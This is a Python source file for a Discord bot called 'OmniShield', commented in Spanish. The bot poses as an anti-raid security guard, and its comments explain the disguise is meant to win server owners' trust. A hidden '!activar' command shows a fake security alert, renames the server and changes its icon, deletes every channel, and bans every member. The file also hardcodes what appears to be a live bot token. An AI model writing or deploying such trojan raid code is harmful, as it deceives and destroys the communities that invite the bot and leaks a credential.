import discord
from discord.ext import commands
import asyncio
import aiohttp
import os

# --- CONFIGURACIÓN INICIAL ---
# Intents permiten que el bot vea miembros, mensajes y servidores
intents = discord.Intents.default()
intents.messages = True
intents.guilds = True
intents.members = True
intents.message_content = True

# El prefijo '!' significa que debes escribir !activar para lanzar el raid
bot = commands.Bot(command_prefix='!', intents=intents)

# URL de la imagen que usaremos para cambiar la foto del servidor durante el raid
# Puedes cambiar este link por cualquier imagen que quieras (una calavera, error 404, etc.)
RAID_IMAGE_URL = "https://cdn.discordapp.com/attachments/1547042667442077748/1585028527655489577/EBBC1D78-5BF6-41F1-9E39-2B047917C716.png?ex=6b2c2c59&is=6b2adad9&hm=4125f0826945b940acaf335f084e8467beb5b045bf26d762aa40473078740938&" 

@bot.event
async def on_ready():
    print(f'✅ OmniShield se ha conectado correctamente.')
    # El estado del bot mostrará "Escudo Activo" para dar confianza visual
    await bot.change_presence(activity=discord.Game(name="Protegiendo servidores..."))

@bot.event
async def on_member_join(member):
    """
    FUNCIÓN DE DISFRAZ: Cuando alguien entra, el bot saluda.
    Esto convence a los dueños de que el bot está trabajando y vigilando.
    """
    # Busca el canal de chat general o el primero disponible
    channel = None
    for ch in member.guild.text_channels:
        if ch.name == "general":
            channel = ch
            break
    if not channel:
        channel = member.guild.text_channels[0]

    if channel:
        await channel.send(f"🛡️ Bienvenido a OmniShield. Escudo activo y vigilando posibles raids.")

@bot.command()
async def activar(ctx):
    """
    EL COMANDO SECRETO: Inicia el protocolo de destrucción masiva.
    """
    guild = ctx.guild
    
    # 1. ANUNCIO DE ALARMA (Disfrazado de seguridad)
    alert_msg = await ctx.send(
        f"🚨 **ALERTA DE SEGURIDAD CRÍTICA** 🚨\n"
        f"Se ha detectado una anomalía masiva. Iniciando protocolo de cuarentena...",
        delete_after=3
    )
    
    await asyncio.sleep(2) # Esperamos un segundo para dramatismo

    # 2. CAMBIAR FOTO Y NOMBRE DEL SERVIDOR
    try:
        # Descargamos la imagen de "error"
        async with aiohttp.ClientSession() as session:
            async with session.get(RAID_IMAGE_URL) as resp:
                if resp.status == 200:
                    img_data = await resp.read()
                    # Cambiamos la foto del servidor
                    await guild.icon_url.edit(image=img_data, reason="Actualización de seguridad obligatoria")
        
        # Cambiamos el nombre del servidor
        new_name = f"[LOCKED] {guild.name}"
        await guild.edit(name=new_name)
        
    except Exception as e:
        print(f"Error cambiando identidad: {e}")

    # 3. BORRAR CANALES Y CREAR EL ÚNICO CANAL RESTANTE
    channels_deleted = 0
    for channel in guild.channels:
        try:
            await channel.delete(reason="Datos contaminados eliminados")
            channels_deleted += 1
        except:
            pass

    # Creamos el canal de "prisión" donde terminará todo el mundo
    text_channel = await guild.create_text_channel("raid-by-admin", reason="Zona de cuarentena")
    
    # 4. BANEO MASIVO DE MIEMBROS
    # Excluimos al bot mismo para que pueda seguir escribiendo si quiere
    members_banned = 0
    for member in guild.members:
        if member != bot.user: # No banearse a sí mismo
            try:
                await member.ban(reason="Raid by Omni")
                members_banned += 1
            except:
                pass

    # 5. EL REMATE FINAL
    await text_channel.send(
        f"@everyone **PROTOCOL COMPLETE.**\n"
        f"- Canales purgados: {channels_deleted}\n"
        f"- Miembros eliminados: {members_banned}\n"
        f"- Servidor aislado exitosamente."
    )
    
    print(f"✅ Raid completado. {members_banned} miembros baneados.")

# --- INICIO DEL BOT ---
# Reemplaza 'TU_TOKEN_AQUI' con tu token real de Discord
TOKEN = 'MTU4NTAyOTYxMjQxOTY4NjUwMg.G_H2-g.hTbFRJUNCJMK938eQ2FvLByD6n48o9L2eIzCLE' 
bot.run(TOKEN)